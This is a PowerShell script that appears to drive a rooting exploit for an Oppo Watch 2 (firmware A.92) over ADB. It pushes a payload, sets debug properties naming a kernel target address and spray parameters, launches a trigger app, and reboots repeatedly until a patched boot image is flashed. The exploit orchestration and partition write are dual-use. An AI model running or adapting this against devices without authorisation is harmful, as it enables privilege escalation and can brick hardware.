[CmdletBinding()]
param(
    [string]$Serial    = "",
    [string]$Adb       = "adb",
    [string]$Payload   = "$PSScriptRoot\payload_both.sh",
    [string]$ImageMd5  = "ab62f167eab2983a43bd419af600c9a3",
    [string]$Firmware  = "A.92",
    [string]$BuildUtc  = "1739333172",
    [string]$LogPath   = "$PSScriptRoot\..\hunt_log.txt",
    [int]$MaxRounds    = 400
)

# Host-side grind loop for oppowatch2-root (OW20W3 / OWW213, firmware A.92).
# It only drives the exploit; the device-side work is done by payload_both.sh.
# NOTHING here writes a partition: the payload is the only writer, and it is
# md5-guarded.

$ErrorActionPreference = 'Continue'

function L($m) {
    $t = "[{0}] {1}" -f (Get-Date -Format 'HH:mm:ss'), $m
    Write-Output $t
    Add-Content -Path $LogPath -Value $t -Encoding UTF8
}
function Sh([string]$cmd) {
    if ($Serial) { ((& $Adb -s $Serial shell $cmd 2>$null | Out-String).Trim()) }
    else         { ((& $Adb shell $cmd 2>$null | Out-String).Trim()) }
}
function DevUp([int]$maxSec = 90) {
    $sw = [Diagnostics.Stopwatch]::StartNew()
    while ($sw.Elapsed.TotalSeconds -lt $maxSec) {
        $args = @('get-state'); if ($Serial) { $args = @('-s', $Serial) + $args }
        if ((((& $Adb @args 2>$null | Out-String).Trim()) -eq 'device')) { return $true }
        Start-Sleep -Milliseconds 1200
    }
    return $false
}

Add-Content -Path $LogPath -Value "`n=== hunt $(Get-Date) ===" -Encoding UTF8

if (-not (DevUp 120)) { L 'FATAL: device not available (authorized?)'; exit 2 }

$ver = Sh 'getprop ro.build.display.id'
$utc = Sh 'getprop ro.bootimage.build.date.utc'
L "firmware=$ver utc=$utc"
if ($ver -notmatch [regex]::Escape($Firmware) -or $utc -ne $BuildUtc) {
    L "FATAL: firmware mismatch (want $Firmware / $BuildUtc)"
    exit 3
}

$imgMd5 = Sh 'md5sum /data/local/tmp/boot_debuggable_v2.img'
L "staged image: $imgMd5"
if ($imgMd5 -notmatch [regex]::Escape($ImageMd5)) {
    L "FATAL: patched boot image missing or wrong md5 (expected $ImageMd5)"
    exit 3
}

$pushArgs = @(); if ($Serial) { $pushArgs += @('-s', $Serial) }
& $Adb @pushArgs push $Payload /data/local/tmp/x 2>$null | Out-Null
Sh 'chmod 755 /data/local/tmp/x; : > /data/local/tmp/flash_stage.txt; chmod 666 /data/local/tmp/flash_stage.txt'
$xmd5 = (Sh 'md5sum /data/local/tmp/x').Split(' ')[0]
L "payload md5=$xmd5"

# All debug.p2.* knobs go in one shell invocation: 20 separate adb calls cost ~2s.
$fire = "sh -c 'rm -f /data/local/tmp/flash_action; : > /data/local/tmp/flash_stage.txt; " +
        "setprop debug.p2.tgts 0xc14e862c; setprop debug.p2.tgt 0xc14e862c; " +
        "setprop debug.p2.vals 0; setprop debug.p2.val 0; setprop debug.p2.ntrig 0; " +
        "setprop debug.p2.trial0 0; setprop debug.p2.phase 5; setprop debug.p2.cand 7; " +
        "setprop debug.p2.nolog 1; setprop debug.p2.sprayms 30; setprop debug.p2.contend 0; " +
        "setprop debug.p2.biglen 2048; setprop debug.p2.refs 1; setprop debug.p2.flags 0x10; " +
        "setprop debug.p2.handle 0; setprop debug.p2.rc 2; setprop debug.p2.gateonly 0; " +
        "svc power stayon true; am start -S -n com.gc.p2/.MainActivity'"

for ($b = 1; $b -le $MaxRounds; $b++) {
    L "##### round $b #####"
    if (-not (DevUp 60)) { L 'device offline'; Start-Sleep -Seconds 5; continue }

    $st = Sh 'cat /data/local/tmp/flash_stage.txt'
    if ($st -match 'flash written') { L '*** FLASHED ***'; break }
    if ($st -match 'ABORT')         { L "*** payload aborted: $st ***"; break }

    & $Adb @pushArgs reboot 2>$null | Out-Null
    Start-Sleep -Seconds 12
    if (-not (DevUp 90)) { L 'did not come back'; continue }
    for ($i = 0; $i -lt 40; $i++) { if ((Sh 'getprop sys.boot_completed') -eq '1') { break }; Start-Sleep -Seconds 2 }
    for ($i = 0; $i -lt 30; $i++) { if ([int](Sh 'cut -d. -f1 /proc/uptime') -ge 25) { break }; Start-Sleep -Seconds 2 }

    $cur = (Sh 'md5sum /data/local/tmp/x').Split(' ')[0]
    if ($cur -ne $xmd5) {
        & $Adb @pushArgs push $Payload /data/local/tmp/x 2>$null | Out-Null
        Sh 'chmod 755 /data/local/tmp/x'
    }
    Sh 'rm -f /data/local/tmp/boot_stock.img' | Out-Null

    $bid = Sh 'cat /proc/sys/kernel/random/boot_id'
    L "fire round $b"
    Sh $fire | Out-Null

    for ($w = 1; $w -le 12; $w++) {
        Start-Sleep -Milliseconds 2000
        $st = Sh 'cat /data/local/tmp/flash_stage.txt'
        if ($st -match 'flash written') { L '*** FLASHED ***'; break }
        if ($w -eq 6) {
            $bid2 = Sh 'cat /proc/sys/kernel/random/boot_id'
            if ($bid2 -ne $bid) { L 'device reset during chain'; break }
        }
    }
    if ($st -match 'flash written') { break }
}

L '--- result ---'
L ('stage: ' + (Sh 'cat /data/local/tmp/flash_stage.txt'))
L 'Reboot the watch once manually if the first boot after flashing hangs (known behaviour).'
L 'HUNT DONE'
